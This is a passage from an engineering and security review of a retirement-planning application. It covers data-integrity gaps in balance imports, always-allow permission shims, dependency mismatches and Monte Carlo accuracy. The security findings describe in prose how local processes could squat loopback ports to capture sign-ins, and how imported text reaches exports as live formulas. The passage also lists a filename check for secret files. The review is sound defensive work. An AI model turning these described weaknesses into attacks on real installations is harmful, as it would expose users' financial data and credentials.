| Security pass: exports (workbook, CSV, dashboard HTML, downloads), credential storage and backups | finding_identified | security | src/reporting/workbook_common.py:125-165; src/csv_exchange/text_csv.py:38-46; src/reporting/dashboard.py:33-46,340-357; src/secrets_store.py:1-265 | R1214-SEC-09, R1214-SEC-10, R1214-SEC-11, R1214-SEC-13 | Excel's handling of a locally written workbook (Protected View, WEBSERVICE prompts) was not validated. Not every innerHTML site in the planner front end was read. |
| Secret handling and secret scanning of repository contents | could_not_validate | orchestrator | manifest.json security_context — run_secret_scanning reported GitHub Advanced Security is not enabled; a filename-only check (git ls-files for .env*, *.pem, *.key, id_rsa) matched nothing; src/market_data.py:177-191 — API keys redacted in logged URLs and exceptions (architect) | none | File contents were not scanned for secrets. Untracked local folders (local_state/, saved_plans/, Monarch Extractor/ HAR captures and browser profile) were not inspected and may contain personal data. |
| GitHub work-item context (issues, pull requests, pending work) | partially_inspected | orchestrator | manifest-github.json — 0 open issues; 0 flagged/pending issues; 5 closed issues all under the explicit exclusion; no releases; 3 archive tags; git log (orchestrator): HEAD ac069c0f is the merge of PR #595; git diff 5f9d0cd2..HEAD is empty, so the reviewed code equals main; GitHub dispositions: PR #595 — confirmed (merged 2026-12-14; findings R1214-UX-01, UX-02, UX-06, QA-02, ARC-02, DOC-05); PR #594 — resolved (its browser-only dismissal gap closed by PR #595); otherwise contextual_only; PR #591 — contextual_only (More menu semantics in R1214-UX-10); PR #590 — confirmed (deferred set-up attempt limit, R1214-DOC-05; README not updated, R1214-DOC-03); PR #589 — contextual_only / insufficient_evidence for UI; PR #586 — contextual_only (supports DOC-02's stale NO-GO status; launcher context for UX-11); PR #579 — confirmed (shipped plan still in future/, R1214-DOC-04); PR #578 — confirmed (duplicated L1-L5 text; L1 notice ignores flat opt-out, R1214-DOC-11); PR #562 — contextual_only; PR #556 — contextual_only; PR #524 — contextual_only (not read; dispatcher is a root cause in UX-02); PR #512 — contextual_only; PR #495 — confirmed (F-03 fixes only in FI store, R1214-ARC-01); PR #492 — confirmed (F-02 fix only in FI store, R1214-ARC-01); PR #422 — insufficient_evidence (not read); PR #391 — confirmed (left-nav follow-ups shipped; plan still 'planned', R1214-DOC-04); PRs #552, #539, #534, #527, #525, #494, #485, #482, #477, #473, #469, #461, #457, #435, #433, #432, #418, #404, #402, #401 — insufficient_evidence (seen as search titles only) | none | 22 relevant PRs were seen as titles only; PR review comments were not collected; commit searches covered 30 of 246 'import' matches on main only. Pending work is tracked in-repo, and only BACKLOG.md and future/ plans were checked. |

---

## 4. System health assessment

Each judgement below covers only what was inspected (section 3).

**Architecture.**
- **Strengths:**
  - One route registry drives the remote allow-list and how each route is classed for writes.
  - Workers are confined to their own workspace.
  - Financial Insight reuses the planner's tax code instead of copying it.
- **Weaknesses:**
  - Guarded logic is duplicated across the two balance stores (ARC-01).
  - Multi-tenant scaffolding that always allows is still in place, and new features build on it (ARC-02).
  - Security hardening was applied at each call site instead of in the shared server class (ARC-03).
  - Some import fallbacks are dead, and Financial Insight depends on private names from the planner (ARC-08).
- **Not inspected:** the engine internals and the layering of the service modules.

**Usability and accessibility.**
- **Strengths:** a skip link and shared live regions in the planner, a focus-restore helper, a text-size control from 100% to 200%, keyboard parity in Financial Insight's spending dock, and a well-labelled sign-in page.
- **Weaknesses:** the new needs-your-action workflow has dead ends and silent failures (UX-01, UX-02). The left-nav status words overlap (UX-06). Remote session timeouts behave poorly (UX-03). Financial Insight has keyboard and contrast gaps (UX-04, UX-05). Smaller gaps in semantics, live regions and messages are UX-07 to UX-11.
- **Limits:** nothing was rendered, and no screen reader or automated checker was run.

**Documentation.**
- **Strengths:** the living documents are clearly tiered (DESIGN, FINANCIAL_METHODS, SECURITY_MODEL, runbook, CONTRIBUTING), and FINANCIAL_METHODS records the modelling limitations honestly.
- **Weaknesses:**
  - The household README's statements about exposure, sign-in and privacy are out of date (DOC-01, DOC-03, DOC-09).
  - The multi-user server's status is out of date (DOC-02).
  - Shipped plans remain in `future/`, and deferred work is not tracked (DOC-04, DOC-05).
  - Two test-file citations are stale (DOC-07).
  - The security model credits a switch that does nothing (ARC-02).
- **Limits:** 32 of the 33 documents with an uncertain status were not resolved.

**Quality and testing.**
- **Strengths:** a large test inventory (counts from reconnaissance, not re-verified), regression tests named after the defects they cover, a contract test for route declarations, and a future-date regression test on the Financial Insight side.
- **Gaps:**
  - There is no planner-side future-date test (ARC-01).
  - The attention tests skip the failed-balance-job branch and depend on live reference data (QA-02).
  - Two tests fix the portability on and off results as equal, which hard-codes the defect in FIN-02.
  - The Monte Carlo label test covers only two household shapes (FIN-01).
  - The estate-exemption defect (FIN-08) can only be reproduced with a pinned clock or a fixture dataset once 2027 begins.
- **Not checked:** whether any test passes.

**Financial correctness.**
- **Strengths:** dated and sourced tax rows, a tier builder for IRMAA, per-member start ages for required distributions, and recent law changes modelled (the senior deduction, the deduction for non-itemizers' charitable gifts, and the SALT cap phase-down).
- **Defects:**
  - Arithmetic: survivor Social Security (FIN-03), estate portability and the exemption year (FIN-02, FIN-08), and Financial Insight's tax on realized gains (FIN-07).
  - Data currency: the Medicare Part B default and the Part D and out-of-pocket fallbacks (FIN-04).
  - Displayed guidance and workbook text: the Charitable Giving text (FIN-06), and the RMD Audit sheet's single start age (FIN-09).
  - Evidence gap: the Monte Carlo tolerance label has not been tested on plans that are funded but at risk (FIN-01).
- **Scope gap:** inherited IRAs cannot be modelled (FIN-05).
- **Not inspected:** the withdrawal cascade, the Roth optimizer, state tax, AMT, NIIT, ACA credits, and the Illinois and New York estate functions.
- **Verification limits:** 2027 reference values were not checked against primary sources.

**Data integrity.**
- Monarch balance import: medium risk (ARC-01, which absorbs QA-01).
- YTD "Add without replacing" import: merges identical rows within a file, which may be intended policy (QA-03).
- Plan CSV round-trip fidelity and broker parsers were inspected only in part.

**Security and privacy.**
- **Strengths:** the gateway strips client credentials and proxy headers, the remote allow-list denies by default, and the Admin app checks several request properties before trusting a request. API keys are redacted in logs. Workers and the gateway reserve their ports exclusively.
- **Gaps:**
  - Ports can be taken over by another account (ARC-03).
  - A control that does nothing is recorded as fixed (ARC-02).
  - Prices can fall back to plain HTTP (ARC-06).
  - The privacy and exposure statements are wrong (DOC-01, DOC-09).
  - Lost-phone advice is incomplete (DOC-03).
  - The password check during passkey set-up has no attempt limit, and this is not tracked anywhere (DOC-05).
- **Not available:** secret scanning of file contents.
- **Security pass (added after the panel).** The pass covered most of what the panel had not inspected: gateway internals, the identity store, WebAuthn, backups, shares, the import parsers and the exports. It confirmed 11 findings and partially confirmed 2: one medium, twelve low, none critical or high (R1214-SEC-01 to -13).
  - **Threat model.** Internet strangers reach only the gateway's Funnel listener and Financial Insight's 5058 listener. Signed-in household members reach their own worker through the gateway. Other local Windows accounts (including worker accounts) are untrusted. Malicious data arrives only through imports the owner or a member chooses to load.
  - **Strengths confirmed:** deny-by-default gate with Host, Origin, Sec-Fetch-Site and CSRF checks before routing; 256-bit session tokens stored hashed, rotated and revoked correctly; owner- or grantee-scoped shares bound to their row by hash; correctly configured passkeys; fsguard handle pinning for backup and restore; no unsafe deserialization or shell use with imported values; account numbers masked at the storage boundary; a pinned, redirect-refusing Monarch connector that never logs tokens.
  - **Main gaps:** Financial Insight's internet-facing 5058 listener lacks the gateway's pre-auth hardening (SEC-01); Financial Insight's sign-in throttling is account-wide and global, and its password re-checks are unlimited (SEC-02, SEC-03); X-Forwarded-For can be forged by local processes (SEC-08); imported text reaches workbook and CSV exports as live formulas and the HTML dashboard unescaped (SEC-09 to SEC-11); gateway backups carry sealed connector tokens that the security model says are excluded (SEC-13).
  - **Still not inspected:** gateway ACL and key-ACL code, `secret_box.py`, the gateway HTML/JS pages, the Admin app, 1099-B matching and wash sales, and the Monarch Extractor outbox.

**Performance.**
- Not assessed. Nothing was measured, and the build subprocess, Monte Carlo cost and front-end load were not inspected. No performance finding is reported.

---

## 5. Material findings

All confirmed and partially confirmed findings are listed below, ordered by severity and then by area. R1214-QA-01 was merged into R1214-ARC-01 (section 13). No finding remains unverified. The financial findings include the changes made at planner sign-off. Those changes are marked "Planner sign-off note" and listed in section 14. R1214-FIN-09 was added at that stage. The security pass findings (R1214-SEC-01 to -13) follow the panel's findings at the end of this section. Evidence citations use the form `path:lines — symbol — what it establishes`.

### R1214-ARC-01 — The planner's Monarch balance import is missing the future-date and held-rename guards that Financial Insight already has

- **Expert:** architect · **Category:** data-integrity / duplicated logic · **Severity:** medium · **Confidence:** high
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Merged duplicate:** R1214-QA-01 (section 13)
- **Evidence:**
  - `src/monarch_balances_import.py:76-110` — import_balance_rows — Guards are the header, an empty file, a stale latest date and a 20% account drop. Nothing checks for a date in the future. Renames are applied by repo.migrate_renames with no snapshot.
  - `financial_trends_reporter/balance_store.py:246-262` — _import_rows — FI rejects any export whose latest date is after tomorrow (F-02), and applies that ceiling to the mirror path too.
  - `src/stores/monarch_repo.py:98-128` — MonarchRepo.migrate_renames — At an 80% history match it moves the saved account match and DELETEs the old key's balance rows from the plan file, with no confirmation and no snapshot. FI holds partial renames in pending_renames instead.
  - `src/stores/monarch_repo.py:140-177` — latest_date / accounts_as_of — The newest stored date drives 'closed': any account whose last row is more than the grace period before MAX(date) is reported closed with balance 0.
  - `src/reconcile.py:278-285` — build_rows — Reconciliation defaults as_of to repo.latest_date(), so one future-dated row reprices every account as of that date.
  - `financial_trends_reporter/plan_balance_sync.py:30-58` — sync — In worker mode FI mirrors the plan's balances with mirror=True. FI's ceiling then rejects the whole mirror while the plan still holds the future row.
  - `src/monarch_upload.py:270-295` — import_balance_rows_for_upload — The browser upload and the Monarch connector both use the planner importer, as does the 04:00 job (monarch_autoimport_job imports import_balances).
  - `tests/test_monarch_balances_import_unit.py:1-2` — (file) — A grep for future/2099/tomorrow matches only the __future__ import, so there is no planner-side future-date test.
  - `documentation/SECURITY_MODEL.md:100,136` — F-02 / F-03 rows — F-02 and F-03 are recorded as fixed, but the fixes describe FI's monarch_balances.sqlite3 only.
  - `src/reconcile.py:39-40, 218-222, 662-671` — AUTO_MAX_ABS / _auto_hold / auto_apply — (merged from R1214-QA-01) Auto-update holds a change only when it exceeds both $5,000 and 10%, so a smaller 'Always update' account can be written to 0 automatically after the daily job's import (src/monarch_autoimport_job.py:146-150).
  - `src/server/monarch_routes.py:38-48` — monarch_upload — (merged from R1214-QA-01) POST /api/monarch/upload is remote=REMOTE_OK, so remote members load balances through the unguarded path.
  - `tests/test_trends_balance_future_date_regression.py:19-54` — test_future_dated_row_is_rejected_and_other_accounts_stay_active — (merged from R1214-QA-01) The future-date regression test exists only for the FI store; no planner-side counterpart was found in the five planner Monarch/reconcile unit test files.
- **Observed behavior:** Two separate guarded importers take the same balances.csv: FI's balance_store and the planner's monarch_balances_import. Wave 1 and wave 3 hardened only FI's (future-date ceiling, held partial renames, pre-import snapshot, purge tool). The planner path, used by the 04:00 job, browser upload (REMOTE_OK) and the connector, accepts a future-dated row and merges heuristic renames by deleting history.
- **Impact:** One future-dated balance row, from an extractor bug or an edited upload, becomes MAX(date) in the plan file. Account Reconciliation then shows every other account as closed at 0. Attention raises spurious '! N' differences. In remote mode FI's mirror of the plan rejects every later sync, so Insight charts freeze with no plan-side purge tool. A false-positive rename silently deletes stored balance history from the plan with no snapshot to restore from. (Merged from R1214-QA-01, verified there:) because auto_apply holds a change only when it is over both $5,000 and 10%, small accounts set to 'Always update' can be written to 0 in the plan without anyone confirming.
- **Affected workflows:** Account Reconciliation; Account Reconciliation auto-update; Checking & Savings waiting notes; Financial Insight balance history in worker mode; Monarch 04:00 auto-import; Monarch CSV upload (remote and local); Monarch connector sync; Needs-your-action flags
- **Root cause:** The guarded import exists in two copies, one per store. Security fixes went into the FI copy only, and no shared validator or parity test holds the two in step.
- **GitHub context:** PR #492 (confirmed); PR #495 (confirmed); PR #512 (contextual_only)
- **Options:**
  1. Extract one stdlib-only guard module (header, finite values, staleness, future ceiling, account drop, rename policy) used by both stores, plus a parity test.
  2. Add the future ceiling, snapshot-before-delete and held renames to the planner importer only, and add a plan-side purge tool.
  3. Make the plan file the only balance store and let FI read it (or keep only the mirror), so there is one guarded import.
- **Recommendation:** Option 1 now: one shared guard, with the planner path rejecting dates after tomorrow and holding partial renames instead of deleting. Add a plan-side purge for rows already poisoned. Consider option 3 as the longer-term simplification.
- **Dependencies:** none
- **Implementation considerations:** balance_store must stay stdlib-only because it runs in the extractor venv, so the shared module must be too. The connector's compare_same_source behaviour must be preserved. A rename-hold UI is out of scope for FI too (SECURITY_MODEL F-03 notes it has none).
- **Risk of change:** Low to medium: tightening guards may reject exports that are accepted today, and held renames change reconciliation behaviour after an account rename.
- **Verification method:** Unit tests: a 2099-dated row is rejected by monarch_balances_import.import_balance_rows. A partial rename is held, not deleted. The plan to FI mirror stays in sync after a rejected import. Plus a parity test that runs both importers over the same fixture rows.
- **Verifier's assessment:** Opened src/monarch_balances_import.py:76-110. The guards are no rows, stale latest date (< today-1) and a 20% account drop. There is no upper date bound, and repo.migrate_renames runs inside the transaction with no snapshot. financial_trends_reporter/balance_store.py:246-262 adds the F-02 ceiling (latest > today+1 is rejected) and applies it to mirror=True too. src/stores/monarch_repo.py:98-128 confirms the 80% heuristic, the map UPDATE and the DELETE of the old key's rows. accounts_as_of (lines 157-177) derives closed status from MAX(date) minus the grace period. src/reconcile.py:278-285 defaults as_of to latest_date(). plan_balance_sync.sync (lines 30-58) mirrors with mirror=True and writes the stamp only on success, so a future row in the plan blocks every later mirror. monarch_upload.import_balance_rows_for_upload and monarch_autoimport_job both route through the planner importer. The only grep hit for future/2099/tomorrow in the planner unit test is the __future__ import. SECURITY_MODEL lines 100 and 136 tie F-02 and F-03 to monarch_balances.sqlite3 and FI's purge tool, and I found no purge or future guard in the planner modules. Not verified: the claim that Attention raises spurious '! N' flags. I did not open src/attention.py, so that impact is inferred. The recommendation fits, and the stdlib-only constraint on the shared module is correctly flagged. Severity medium is right: this is a data-integrity gap, it needs a bad or edited input to trigger, and deleted rows can be recovered from the version_* plan snapshots only if one happens to exist.
- **Linked implementation items:** W1-01, W1-02

### R1214-ARC-02 — The CSV-write switch and permission checks are always-allow shims that new code still relies on, and the switch misses some write routes

- **Expert:** architect · **Category:** dead code / compatibility shim / security posture · **Severity:** medium · **Confidence:** high
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Evidence:**
  - `src/runtime_config.py:59,139-168` — RuntimeConfig / load_runtime_config — allow_csv_write defaults to True and load_runtime_config always passes allow_csv_write=True; no stored setting is read.
  - `src/server/csv_write_gate.py:1-14,78-86` — module docstring / install — Describes 'the operator's CSV writes disabled switch' and installs a before_request hook whose condition can never be false at runtime.
  - `tests/test_csv_write_gate_contract.py:26,84` — (test setup) — Only tests set allow_csv_write False, via monkeypatch.
  - `src/permissions.py:6-25` — LOCAL_PERMISSIONS / UserContext.can — Every permission is always granted, so every _require(...) passes.
  - `src/server/security_audit.py:83-88` — _authorized_and_identity / _current_user — Always returns (True, None) and a fixed 'advisor' user.
  - `src/server/attention_routes.py:9-15` — _skipped — PR #595 added a manage_clients check to hide tax items; it can never skip, so it is dead logic.
  - `src/server/plan_config_routes.py:223-247` — plan_forms_post / plan_forms_patch — Plan Data form saves are writes=UNGATED and never check allow_csv_write, unlike /api/config/rows (lines 159-168).
  - `src/server/plan_routes.py:340-346` — plan_snapshot_restore — Replaces the whole plan file, writes=UNGATED, no switch check, while plan_upload (209-231) and open/reset demo do check.
  - `src/server/holdings_routes.py:72-77` — (UNGATED routes with inline checks) — About 45 handlers repeat an inline allow_csv_write check (grep over src/server) for a value that is constant.
  - `documentation/SECURITY_MODEL.md:134` — PR-07 row — PR-07 is marked Fixed and says operators can flip the switch.
  - `documentation/DESIGN.md:108-114,997-1018` — §3.3 / inert machinery list — §3.3 presents the switch as an operator control. The inert-machinery list covers permissions but not the switch, and lines 1016-1017 still say CORS sets Access-Control-Allow-Origin: *, which app_core.py:1267-1275 says was removed.
- **Observed behavior:** The route registry's write classes, the before_request gate, about 45 inline checks and every _require() call enforce values that are constant in production. Where the switch would matter, its coverage is uneven: Plan Data forms and snapshot restore write the plan without it. New features keep building on the shims (PR #595 attention _skipped and its PLAN_WRITE dismiss).
- **Impact:** Reviewers and the security model credit controls that do not exist (PR-07 'Fixed'). Effort goes into classifying and testing a switch nobody can turn off. If the switch is ever made real, the primary Plan Data editor and snapshot restore would bypass it. Remote isolation actually rests on the per-user worker process and the route allow-list, which the docs do not state plainly.
- **Affected workflows:** All plan-writing routes; Remote worker access model; Security review and onboarding
- **Root cause:** SaaS and multi-tenant scaffolding was kept as unreachable code. The write switch was hardened at the routing layer without making the setting loadable.
- **GitHub context:** PR #595 (confirmed); PR #495 (contextual_only)
- **Options:**
  1. Remove the switch: drop allow_csv_write, the PLAN_WRITE/UNGATED distinction or its gate, and the inline checks. Document that remote isolation is process, workspace and allow-list based.
  2. Make the switch real: load it from app.db or the environment. Declare /api/plan/forms and /api/plan/snapshot/restore PLAN_WRITE, and add a contract test that any route writing through edit_active_plan or workspace_store(write=True) is PLAN_WRITE.
  3. Keep the shims but mark them inert in DESIGN.md §3.3 and SECURITY_MODEL PR-07, and stop adding permission-dependent logic.
- **Recommendation:** Owner decision between option 1 (simplest) and option 2 (if a read-only operator mode is wanted). Either way, correct SECURITY_MODEL PR-07 and DESIGN.md §3.3 and lines 1016-1017 now, and delete attention_routes._skipped.
- **Dependencies:** none
- **Implementation considerations:** The remote allow-list must stay, since it reads the same registry. Option 1 touches about 45 handlers and the csv_write_gate and rental tests. Option 2 needs a settings key and an admin UI toggle.
- **Risk of change:** Option 1: low runtime risk (removes always-true branches) but a wide diff. Option 2: medium, because new 403s appear on paths that never had them.
- **Verification method:** Option 2: the contract test fails when forms or snapshot restore are UNGATED, and a functional test with the switch loaded off refuses both. Option 1: grep shows no allow_csv_write left, and the route manifest regenerates.
- **Verifier's assessment:** Confirmed in the code. src/runtime_config.py:59 defaults allow_csv_write to True, and line 148 hardcodes allow_csv_write=True in load_runtime_config. permissions.py:6-25 grants every permission. security_audit.py:83-88 always returns (True, None) and a fixed advisor user. attention_routes._skipped (lines 9-15) can never return ('tax',). plan_config_routes.py: /api/config/rows passes allow_csv_write to the service (and config_service.py:508 checks it), but /api/plan/forms POST and PATCH (lines 223-247) are UNGATED with no check. plan_routes.py:340-346 snapshot restore is UNGATED with no check, while plan_upload (209-231) and /api/plan/blank (workbook_routes 609-614) do check. grep finds 50 allow_csv_write hits in src/server, consistent with about 45 inline checks. SECURITY_MODEL:134 PR-07 says 'Fixed' and refers to an operator who flips the switch. DESIGN.md:108-114 calls it 'the operator's CSV-write switch'. DESIGN.md:1016-1017 still says CORS sets '*', while app_core.py:1267-1275 says the wildcard was removed (SEC-1), so the doc is stale. One mitigation the finding acknowledges: DESIGN.md:997-1013 already describes the permission machinery as 'present but inert', though not the CSV switch. There is no runtime exploit today, because the switch can never be off. The harm is misleading assurance, plus a coverage gap if the switch is ever made real. Medium is at the upper edge for this; it is kept because the security model credits a control that does not exist.
- **Linked implementation items:** W0-01, W1-11, W2-02

### R1214-ARC-03 — Financial Insight, Admin and planner listeners can have their loopback port taken over; only the gateway and workers bind it exclusively

- **Expert:** architect · **Category:** security / remote access · **Severity:** medium · **Confidence:** medium
- **Inspection status:** finding_identified · **Verification status:** partially_confirmed
- **Evidence:**
  - `src/http_runtime/server.py:72-80` — LocalHTTPServer — allow_reuse_address = True (SO_REUSEADDR) and no SO_EXCLUSIVEADDRUSE.
  - `src/remote_worker.py:147-168` — _exclusive_server_class — States that on Windows a SO_REUSEADDR socket's port can be taken by another process, letting one user capture another's traffic, and fixes this only for workers.
  - `src/gateway/server.py:133,164-165` — (gateway server class) — The gateway also disables reuse and sets SO_EXCLUSIVEADDRUSE.
  - `financial_trends_reporter/main.py:534-539,557-565,582-590` — _port_in_use / main — FI's local (5057) and remote (5058, the Tailscale Funnel target with password/passkey sign-in) listeners use LocalHTTPServer. If 5057 is already answering, the launcher opens the one-time token URL against whatever is listening. If 5058 is busy, the remote listener is silently not started.
  - `admin_app/main.py:97-135` — _port_in_use / main — Same pattern for the Admin app (5056): the comment acknowledges the SO_REUSEADDR risk, and if the port is busy open_running_app hands the one-time URL to the occupant.
  - `admin_app/trust.py:1-16` — module docstring — The threat model includes worker accounts on the same host reaching loopback (review X-1).
- **Observed behavior:** Listeners that carry owner credentials or sign-ins bind with SO_REUSEADDR and treat 'port already answering' as 'our app is running': FI 5058 (internet-facing via Funnel), FI 5057, Admin 5056 and planner 5050. The project already treats co-hosted worker accounts as untrusted and fixed exactly this for workers and the gateway.
- **Impact:** A process under another local account (for example a compromised worker account) that binds 127.0.0.1:5058 first, or co-binds it, receives Funnel traffic including FI sign-in passwords. One holding 5057 or 5056 is handed the owner's one-time handoff URL and can impersonate the app UI.
- **Affected workflows:** Financial Insight remote sign-in (5058); Financial Insight and Admin app launch handoff; Multi-user host co-tenancy
- **Root cause:** The exclusive-bind fix was applied per call site (worker, gateway), not in the shared LocalHTTPServer. The launchers' 'already running' detection is a bare TCP connect with no identity check.
- **Options:**
  1. Make LocalHTTPServer exclusive by default (allow_reuse_address False plus SO_EXCLUSIVEADDRUSE on Windows), opting out only where needed.
  2. Keep reuse but verify identity before handoff (for example a challenge against the local token gate) and refuse to run when the remote port is held by another process.
  3. Document the risk and require Funnel or listeners only on hosts with no worker accounts.
- **Recommendation:** Option 1, plus option 2's identity check before open_running_app hands over a one-time URL. Also make a busy remote port a startup error rather than a silent skip.
- **Dependencies:** none
- **Implementation considerations:** Restart-after-crash on Windows does not need SO_REUSEADDR, since TIME_WAIT matters less for listeners there. Check desktop mode and e2e server startup still bind. On non-Windows, disabling reuse can delay rebinding after a restart.
- **Risk of change:** Low to medium: a quick restart may report 'port in use' where today it silently succeeds.
- **Verification method:** Test that LocalHTTPServer sets SO_EXCLUSIVEADDRUSE on Windows (as the worker test likely does). Manual check: on the multi-user host, a second process run as a worker account cannot bind 5058 while FI runs, and FI refuses to start when 5058 is held.
- **Verifier's assessment:** Code facts confirmed. http_runtime/server.py:72-80 sets LocalHTTPServer allow_reuse_address=True. remote_worker.py:147-168 and gateway/server.py:128-133 and 160-165 opt out of reuse and set SO_EXCLUSIVEADDRUSE, and the worker docstring states the cross-process takeover risk. financial_trends_reporter/main.py:534-590 uses LocalHTTPServer for 5057 and 5058, hands off to open_running_app when 5057 answers, and when 5058 is busy only prints a stderr line and continues (a soft skip, not entirely silent). admin_app/main.py:97-135 has the same pattern. Two corrections. (1) The squat-first impact is already recorded as a known residual in SECURITY_MODEL.md:108 (X-1): 'A rogue process that binds 5056/5057 before the real app would receive the launcher's token header'. That part is not new. It is also understated in the finding: open_running_app (local_token_gate.py:215-228) sends the per-boot X-Local-Token itself to the occupant, not just a one-time URL. (2) Whether another Windows account can co-bind or take over a SO_REUSEADDR loopback socket that is already bound depends on Windows enhanced socket security, which restricts cross-account port reuse. The worker comment asserts the risk, but I did not verify it for this host or OS. What is genuinely new is the 5058 Funnel listener and the inconsistent per-call-site hardening. Kept at medium with medium confidence because of that unresolved OS-semantics assumption.
- **Linked implementation items:** W2-01

### R1214-ARC-04 — Dependency declarations disagree: 1099-B PDF import depends on an undeclared package, and the manifests differ

- **Expert:** architect · **Category:** dependencies · **Severity:** medium · **Confidence:** high
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Evidence:**
  - `src/broker_1099b/pdf_text.py:1-30` — _import_pypdf / extract_text — pypdf is optional. Without it a PDF raises PdfUnavailable telling the user to 'pip install pypdf'.
  - `frontend/js/dashboard_decomp_sales_1099b.js:111,155` — (file input) — The 1099-B statement picker accepts .pdf / application/pdf, so the PDF path is user-facing.
  - `requirements.txt:1-27` — (runtime manifest) — No pypdf and no requests. segno is pinned here.
  - `pyproject.toml:55-67` — [project].dependencies — Omits segno (present in requirements.txt), pypdf and requests.
  - `src/market_data.py:40-44,576-590,881-918` — requests import / _session — requests is optional with a urllib fallback. It appears only in requirements-dev.lock (a git grep found it nowhere else), so dev and test runs use a different HTTP transport than a clean runtime install.
  - `retirement_planner.spec:75-87,161` — hidden_imports / excludes — No pypdf in hiddenimports, so the frozen build includes it only if it happens to be installed in the build environment, and requirements-build declares nothing for it.
- **Observed behavior:** Four manifests (pyproject, requirements*.txt with locks, the PyInstaller spec, and requirements-gateway without a lock) disagree. A user-facing import feature depends on a package no manifest declares.
- **Impact:** In a clean or shipped install, a desktop user who picks a 1099-B PDF gets an instruction to pip install a package, which they cannot do in the frozen app. Price-fetch behaviour differs between dev and shipped installs (the requests vs urllib transports). pyproject-based installs miss segno, which the gateway TOTP QR code needs.
- **Affected workflows:** 1099-B broker statement import (PDF); Market price refresh; Gateway TOTP enrolment
- **Root cause:** Optional imports were added without a policy for declaring them, and there is no check that pyproject and requirements agree.
- **Options:**
  1. Declare pypdf (runtime and build locks, spec hiddenimports) and requests (or remove the requests path), and sync pyproject with requirements.txt.
  2. Keep pypdf optional, but hide or disable the .pdf option in the UI when the server reports it unavailable, and say so in plain words.
  3. Add a contract test comparing pyproject dependencies with requirements.txt and listing optional imports explicitly.
- **Recommendation:** Option 1 for pypdf and segno, plus option 3's consistency test. Decide whether to keep requests at all, since urllib already covers every call.
- **Dependencies:** none
- **Implementation considerations:** pypdf must be added to the hash locks via tools/lock_requirements.py, and licence notices checked. Removing requests simplifies market_data.
- **Risk of change:** Low.
- **Verification method:** Build the exe and upload a 1099-B PDF fixture. Add a test that every non-stdlib import in src/ is either declared or on an explicit optional list.
- **Verifier's assessment:** src/broker_1099b/pdf_text.py:1-30 imports pypdf optionally, and without it raises PdfUnavailable with a 'pip install pypdf' message. frontend/js/dashboard_decomp_sales_1099b.js:111 and 155 accept .pdf and branch on it. git grep finds no pypdf in any requirements*, lock, pyproject or spec file, and tests use importorskip('pypdf'). In requirements.txt segno is pinned at line 27, and pyproject.toml:55-67 omits it (segno is in the spec hiddenimports, so the frozen build has it). requests appears only in requirements-dev.lock:1240, where it is probably transitive, and market_data.py:40-44 falls back when it is missing. Mitigation: the error is clean and offers 'paste the statement text' as an alternative, so this is a degraded feature, not a crash. That argues for the lower end of medium. The impact on the requests transport is plausible but I did not trace which calls use _SESSION. The main pypdf gap stands.
- **Linked implementation items:** W4-01

### R1214-FIN-01 — The within-8-points Monte Carlo label has not been tested on plans that are funded but at risk

- **Expert:** financial_planner · **Category:** monte-carlo-fidelity · **Severity:** medium · **Confidence:** low
- **Inspection status:** finding_identified · **Verification status:** partially_confirmed
- **Evidence:**
  - `src/planning_engines.py:3086-3133` — monte_carlo — src/planning_engines.py:3086-3133 — monte_carlo — the vectorized batched engine is the default. The exact scalar engine runs only when mc_engine_mode opts into it.
  - `src/planning_engines.py:2990-3014` — MC_VECTORIZED_PARITY_TOLERANCE_PP, MC_PARITY_DEMONSTRATED_POLICIES — src/planning_engines.py:2990-3014 — MC_VECTORIZED_PARITY_TOLERANCE_PP — the comment records the band tightened from 10 to 5 points, then widened from 5 to 6 and from 6 to 8 points. The gate's frozen fixture reads 6.25 points, and seeds at n=400 read up to +7.00 points, so the 8-point band sits at about the sampling noise. The tolerance label is granted per Roth policy, not per household shape.
  - `src/engine_sections/monte_carlo_headline.py:642, 936-945` — base_plan_shortfall / mc_approximation_status — src/engine_sections/monte_carlo_headline.py:642,936-945 — base_plan_shortfall — the only trigger for the 'approximate / upper bound' status is an unfunded gap in the deterministic base plan. Any other plan is labelled TOLERANCE_BOUNDED.
  - `src/governance.py:64-76` — model_risk_rating — src/governance.py:64-76 — model_risk_rating — TOLERANCE_BOUNDED output tells the user the headline 'is tested to stay within 8 percentage points of the exact scalar engine'.
  - `documentation/archive/reference/MC_PARITY_MEASUREMENT_WI036.md:20-75, 96-112` — WI-036 paired-path study — documentation/archive/reference/MC_PARITY_MEASUREMENT_WI036.md:20-75 — results table. Households at 100% exact success agree within 1.7 points; the document itself says this does not show 'that the gap is small near a decision boundary'. Pressure households read +6.4 to +23.6 points optimistic and the depleted one +63. Lines 96-112: the number itself is still unrepaired.
  - `tests/test_mc_headline_paired_path_default_tier_regression.py:31-60` — test_headline_status_reflects_whether_the_base_plan_is_funded — tests/test_mc_headline_paired_path_default_tier_regression.py:31-60 — the label test covers only baseline_balanced_couple (100% success) and pressure:0.6 (flagged as shortfall). No test checks the pressure:0.7 or pressure:0.8 shapes, where the measured gap is 6 to 18 points.
  - `documentation/reference/BACKLOG.md:33` — QA-006 backlog row — documentation/reference/BACKLOG.md:33 — the 14 to 18 point optimistic level bias is an open backlog item. documentation/FINANCIAL_METHODS.md:122 (C3) and :213 (R13) record the same.
- **Observed behavior:** The headline success rate shown in the workbook KPI, the Planner and the Roth and claim-age optimizers comes from the vectorized replay engine by default. On paired paths it measured 6 to 24 points higher than the exact engine for households whose true success rate is 50 to 70%, and 63 points higher for a depleted household. A plan whose deterministic base plan is funded is labelled 'within 8 points of the exact engine'. That claim has only been demonstrated for households at 100% success.
- **Impact:** The success rate is the most decision-relevant figure, and its accuracy has not been measured where decisions are made (roughly 50 to 90% success) for plans whose deterministic base plan is funded. Such a plan carries the 'within 8 points' label without evidence for its class. Hypothetical illustration only, with no measured household behind it: a plan shown at 75% under that label could read materially lower on the exact engine. The same engine feeds the Roth optimizer's 95% feasibility gate, the Social Security claim-age sweep and sustainable-spending outputs, so any optimistic bias there would make recommendations lean too aggressive.
- **Affected workflows:** Monte Carlo headline KPI and workbook summary; Roth conversion optimizer feasibility gate; Social Security claim-age sweep; Sustainable spending estimate; Advisor-readiness / model risk rating
- **Root cause:** The replay allocation reuses the deterministic engine's per-bucket draws, so a sampled path is not asked to fund the full need. The disclosure guard keys on deterministic shortfall rather than on how close the plan is to failure. Tolerance evidence comes from fully funded fixtures.
